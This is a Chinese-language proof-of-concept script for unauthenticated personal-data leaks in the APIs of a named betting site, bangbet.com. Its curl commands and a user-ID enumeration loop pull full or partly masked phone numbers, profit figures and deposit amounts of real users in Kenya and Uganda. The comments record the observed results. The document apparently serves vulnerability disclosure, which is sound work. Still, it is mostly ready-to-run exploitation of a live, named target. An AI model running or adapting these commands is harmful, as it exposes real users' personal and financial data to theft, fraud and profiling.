# bet-api 推荐/榜单接口未授权 PII 泄露（零凭据）
# 目标族：bet-api.<brand>.com（AWS ELB 直连）+ bet-apic.<brand>.com（CloudFront 镜像）
# 实测品牌：bangbet.com / country=ke|ug

### 0. 前置
# - 零 Cookie、零 token、零签名头（不需要 token/time/r）
# - 有系统代理时强制 --noproxy '*'
# - country 取目标运营国：ke / ug / tz / ng

### 1. 批量完整手机号（最直接的泄露面）
curl -sk --noproxy '*' \
  'https://bet-api.bangbet.com/api/bet/recommend/search/popular/user?country=ke' \
  -o popular_user.json -w 'HTTP %{http_code} %{size_download}B\n'
# 判据：200 + {"result":1,"info":"success","data":[...]}
#       data[i].recommendUser.phone 为完整号码（如 2547XXXXXX），伴随 id / userAlias /
#       headPortrait（URL 里直接内嵌手机号）/ fansAmount / recentTotalProfile
# 实测：8 条，phone 全部未掩码

### 2. 按 userId 逐条读取任意用户（IDOR 面）
for UID in 24936039 24968238 3341267 24970991; do
  curl -sk --noproxy '*' \
    "https://bet-api.bangbet.com/api/bet/recommend/user/details?userId=${UID}&country=ke" \
    -w "  <- HTTP %{http_code} %{size_download}B\n"
  sleep 1
done
# 判据：200，data.recommendUser.userAlias 已掩码（如 2********899）
#       但 phone 字段仍是完整号码 -> 字段级脱敏缺失，不是设计公开

### 3. 首页推荐位（与 1 不同的数据源，扩大泄露面）
curl -sk --noproxy '*' \
  'https://bet-api.bangbet.com/api/bet/recommend/home/page/topList?country=ke' \
  -o toplist.json -w 'HTTP %{http_code} %{size_download}B\n'
# 实测：92655B，9 个条目中 5 个 recommendUser.phone 为完整号码

### 4. 收益榜：掩码手机号 + 精确盈利金额
curl -sk --noproxy '*' \
  'https://bet-api.bangbet.com/api/bet/profile/queryByCountry?country=ke' \
  -o profits.json -w 'HTTP %{http_code} %{size_download}B\n'
# 实测：3255B，data.europeanCupProfits 50 条：
#   {"id":867,"country":"ke","phone":"2547***08478","profit":45678.0}
# country=ug -> 3343B，单条 profit 达 2259395.0

### 5. 充值播报：手机号尾号 + 充值/奖励金额（可做用户画像）
curl -sk --noproxy '*' \
  'https://bet-api.bangbet.com/api/bet/activity/broadcast?country=ke' \
  -o broadcast.json -w 'HTTP %{http_code} %{size_download}B\n'
# 实测：4059B，50 条 {"phone":"07*****729","country":"ke","depositAmount":100.0,"bonusAmount":50.0}

### 6. CDN 镜像入口同源复测
for H in bet-api.bangbet.com bet-apic.bangbet.com; do
  printf '%-24s ' "$H"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' \
    "https://${H}/api/bet/recommend/search/popular/user?country=ke"
done
# 实测：两个入口都是 200/6648B，内容与 userId 批次完全一致
# 结论：不是单一 ELB 配置问题，两个入口都要修

### 7. 阴性对照（必做）
curl -sk --noproxy '*' 'https://bet-api.bangbet.com/api/bet/sport/list' \
  -o sport.json -w 'HTTP %{http_code} %{size_download}B\n'
# 实测：200/3146B，只有 {"id":"sr:sport:1","name":"Football","eventSize":12}
# 无任何用户字段 -> 证明泄露接口不是“公开赔率内容”

# ---------------------------------------------------------------
# 批量断言（jq）：
#   jq -r '.data[].recommendUser.phone' popular_user.json | grep -vE '\*' | wc -l
#   > 0 即存在未掩码手机号
#   完整号码均为该国手机号段（ke: 254/07），可与国内号段规则交叉确认真实性
# ---------------------------------------------------------------